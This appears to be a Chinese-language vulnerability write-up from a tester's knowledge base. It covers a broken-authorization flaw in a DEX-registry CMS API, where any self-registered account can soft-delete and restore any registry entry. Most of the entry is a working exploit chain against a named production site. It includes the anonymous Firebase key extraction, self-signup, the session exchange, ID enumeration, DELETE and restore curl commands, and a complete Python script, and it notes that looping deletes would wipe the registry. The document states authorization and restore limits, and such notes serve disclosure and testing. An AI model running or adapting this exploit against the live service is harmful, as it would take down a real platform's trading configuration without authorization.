# cms.<apex> /api/dexes：低权自注册会话可软删除/恢复任意 DEX 注册表条目

## 结论
`/api/dexes` 是主站公网 DEX 注册表（`https://dd.<apex>/ds-data/dexes` 同源数据，被站点 DEX 列表与
AMM 交易面板消费）的管理数据集。它的鉴权只有一道：**任意邮箱在 CMS 的 Firebase 项目自助注册后换来的
Auth.js 会话**，没有角色位、没有属主校验、没有邮箱域/邀请限制。

- 读面：持该会话 `GET /api/dexes` → 200，一次性返回全量（实测 628 条），条目含 `id`、`name`、`defaultSwapURL` 等。
- 写面：`DELETE /api/dexes/<id>` → **204**，软删（写 `deletedAt`），删除即时同步到公网注册表与列表。
- 恢复面：`POST /api/dexes/<id>/restore {}` → **201**，`deletedAt` 归零，条目回到注册表，原 `defaultSwapURL` 不变。
- 内容面：`POST /api/dexes`、`POST /api/dexes/<id>` 在完整对象 / 单字段 / 新 id / multipart /
  JSON-Patch / method-override 等 20+ 形态下**一律 400 空体** → 无 create/update，不能改 `swapURL`/`name`。

定性：BFLA / 无授权模型的认证写面。影响 = 完整性 + 可用性（可反复删/恢复；批量删即整站 DEX 配置不可用），
不是内容注入。

> 与同主机 `/api/v2/tokens` 的删除条目（kb: dexscreener-cms-apiv2-tokens-delete-lowpriv-session-no-role）
> 同源但**不同数据集、不同语义**：那条是硬删（回读 404、不可恢复、无 restore 面）；本条是软删 + 配对 restore，
> 且数据同时被主站公网注册表和交易面板消费，所以影响面写的是"业务可用性"。

## 前置条件
1. `cms.<apex>` 可达，且 `/api` 前缀被边缘（Cloudflare Access）豁免、直达源站 Express。
2. 应用为 React Router v7 / Remix（`x-remix-response: yes`）。
3. **直连出网**：平台代理对该类站常 TLS EOF/假响应 → `curl --noproxy '*'`；Python 用
   `requests(...)` 且 `session.trust_env = False`（或 `proxies={'http':None,'https':None}`）。
4. 一个可弃邮箱即可，无需验证/邀请/白名单。

## 完整链路

### 0) 未认证取 Firebase Web API Key
```bash
curl -sS --noproxy '*' -D- 'https://cms.<apex>/Api/<任意>.data' \
  | grep -oE 'DS_CMS_FIREBASE_API_KEY","[^"]+'
# 404 也可能正常（Remix 单路由数据端点），关键看 x-remix-response: yes 与 body 里的 key
```
> key 是客户端公开值，门在应用层；每次现取，别写死。

### 1) Firebase 自助注册
```http
POST /v1/accounts:signUp?key=<FIREBASE_API_KEY> HTTP/1.1
Host: identitytoolkit.googleapis.com
Content-Type: application/json

{"email":"<任意邮箱>@example.com","password":"<随机强口令>","returnSecureToken":true}
```
200 → `idToken` / `localId`；`email_verified=false` 照样被接受。

### 2) 换 CMS 会话（Auth.js / NextAuth credentials）
```bash
CSRF=$(curl -sS --noproxy '*' -c cj 'https://cms.<apex>/api/auth/csrf' | sed -E 's/.*"csrfToken":"([^"]+)".*/\1/')
curl -sS -i --noproxy '*' -b cj -c cj -X POST \
  --data-urlencode "csrfToken=$CSRF" \
  --data-urlencode "email=<同上>" --data-urlencode "password=<同上>" \
  --data-urlencode "callbackUrl=https://cms.<apex>/" \
  'https://cms.<apex>/api/auth/callback/credentials'
# 期望：302 + Set-Cookie: authjs.session-token=...; Path=/; HttpOnly; SameSite=Lax   （注意：无 Secure）
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/auth/session'   # 200 + user.email/firebaseUID
```

### 3) 读面：全量注册表并枚举 id
```bash
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/dexes' -o dexes.json
jq '.data | length' dexes.json          # 实测 628
jq -r '.data[] | [.id, .name] | @tsv' dexes.json | head
# 条目 id 为短随机串，例：4AzX6JLYqwqrEBu-（Kalos）
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' 'https://cms.<apex>/api/dexes'   # 匿名 → 401
```

### 4) 写面：单条软删 + 回读
```bash
ID='4AzX6JLYqwqrEBu-'
curl -sS -i --noproxy '*' -b cj -X DELETE "https://cms.<apex>/api/dexes/$ID"       # → HTTP 204，空体

# 三处回读（缺一不可）
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/dexes/$ID" | jq '{name,deletedAt}'
#   → 200 {"name":"Kalos","deletedAt":"2026-11-18T16:52:05.876Z",...}
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/dexes' | jq '.data|length'    # → 627
curl -sS --noproxy '*' 'https://dd.<apex>/ds-data/dexes' | jq 'length'             # → 627，且该条目消失
```
公网注册表的同步是**即时**的，这是"影响真实落到生产"的关键证据。

### 5) 恢复（消除影响 / 证明可反复）
```bash
curl -sS -i --noproxy '*' -b cj -X POST "https://cms.<apex>/api/dexes/$ID/restore" \
  -H 'Content-Type: application/json' --data '{}'
# → HTTP 201
curl -sS --noproxy '*' -b cj 'https://cms.<apex>/api/dexes' | jq '.data|length'                        # 628
curl -sS --noproxy '*' -b cj "https://cms.<apex>/api/dexes/$ID" | jq '{deletedAt,defaultSwapURL}'     # deletedAt=null，swapURL 未变
curl -sS --noproxy '*' 'https://dd.<apex>/ds-data/dexes' | jq 'length'                                 # 628
```

## 判据与阴性对照
| 动作 | 期望 | 说明 |
|---|---|---|
| `GET /api/dexes` 持会话 | 200，`data.length=N` | 读面成立，同时得到全部 id |
| 匿名 `GET /api/dexes` | 401 | 读面确实受会话保护 |
| `DELETE /api/dexes/<真实id>` 持会话 | 204 空体 | 写面成立 |
| 回读单条 | 200 且 `deletedAt` 非空 | 软删真实落库 |
| 回读列表 / 公网 `dd/ds-data/dexes` | N-1 / 同 N-1 | 生产面同步，非仅 CMS 内部状态 |
| 匿名 `DELETE` 同 id | 401 | 写面必须持该低权会话 |
| `POST /api/dexes/<id>/restore {}` | 201，数量回到 N，`deletedAt=null` | 可回滚；影响是"可反复删/恢复" |
| `POST /api/dexes` 或 `/<id>` 各形态 | 400 空体 | 无内容注入面，别把 400 当"已写入" |

## 影响面
- 任意匿名者（一个可弃邮箱）可下架任意 DEX 条目：主站 DEX 列表与 AMM 交易面板的对应配置即时消失。
- 同会话可一次性枚举全部 id（实测 628 条），循环 DELETE 即可让整个注册表清空 → 全站 DEX 配置不可用（High，完整性+可用性）。
- 无内容注入：不能通过该入口改写 `swapURL`/`name`（POST 全 400），所以不构成前端脚本投毒/跳转劫持链。

## 失败/误判的常见原因
1. **走平台代理** → TLS EOF 或拿到改写响应，结论全错；一律 `--noproxy '*'` / `trust_env=False`。
2. 没带 `authjs.session-token` → 401，容易误判成"端点不存在"。
3. 只看到 204 就收工：必须回读单条 `deletedAt` + 列表计数 + 公网 `dd/ds-data/dexes` 计数。
4. id 直接抄列表但不核对：软删后单条仍能 200（带 `deletedAt`），别把 200 当"删除失败"。
5. restore 未带 `Content-Type: application/json` 或非 `{}` 体 → 非 201。
6. 想用 POST 恢复/改写 → 服务端无 update 面，只能走 `/restore`。

## 操作红线
真实生产注册表：先确认授权，**只删一条可控条目并立即 restore**，删前落盘该条完整 JSON 作证据。
禁止批量 DELETE（脚本留作能力证明即可，不要实跑）。

## 最小复现脚本（Python，只删一条并回滚）
```python
import json, sys, random, string, time
import requests

BASE = "https://cms.dexscreener.com"
s = requests.Session(); s.trust_env = False           # 关掉环境代理：该类站走代理常 TLS EOF
email = "probe%d@example.com" % random.randint(1, 10**9)
pwd   = "".join(random.choices(string.ascii_letters + string.digits, k=20))

# 0) 匿名取 Firebase API key（换站点时现取，勿写死）
r = s.get(BASE + "/Api/%s.data" % random.randint(1000, 9999), timeout=20)
i = r.text.find("DS_CMS_FIREBASE_API_KEY")
key = r.text[i:].split('","')[1].split('"')[0]

# 1) 自助注册
r = s.post("https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=" + key,
           json={"email": email, "password": pwd, "returnSecureToken": True}, timeout=20)
assert r.status_code == 200, r.text

# 2) 换 CMS 会话
csrf = s.get(BASE + "/api/auth/csrf", timeout=20).json()["csrfToken"]
r = s.post(BASE + "/api/auth/callback/credentials",
           data={"csrfToken": csrf, "email": email, "password": pwd, "callbackUrl": BASE + "/"},
           allow_redirects=False, timeout=20)
assert "authjs.session-token" in s.cookies, r.headers

# 3) 读面 + 挑一条
lst = s.get(BASE + "/api/dexes", timeout=30).json()["data"]
print("entries:", len(lst))
tgt = lst[0]; tid = tgt["id"]; print("target:", tid, tgt.get("name"))
open("backup_%s.json" % tid, "w").write(json.dumps(tgt, ensure_ascii=False))

# 4) 软删 + 回读
assert s.delete(BASE + "/api/dexes/" + tid, timeout=20).status_code == 204
print("after delete:", len(s.get(BASE + "/api/dexes", timeout=30).json()["data"]),
      s.get(BASE + "/api/dexes/" + tid, timeout=20).json().get("deletedAt"))

# 5) 立即恢复
r = s.post(BASE + "/api/dexes/" + tid + "/restore", json={}, timeout=20)
print("restore:", r.status_code, "count:", len(s.get(BASE + "/api/dexes", timeout=30).json()["data"]))
```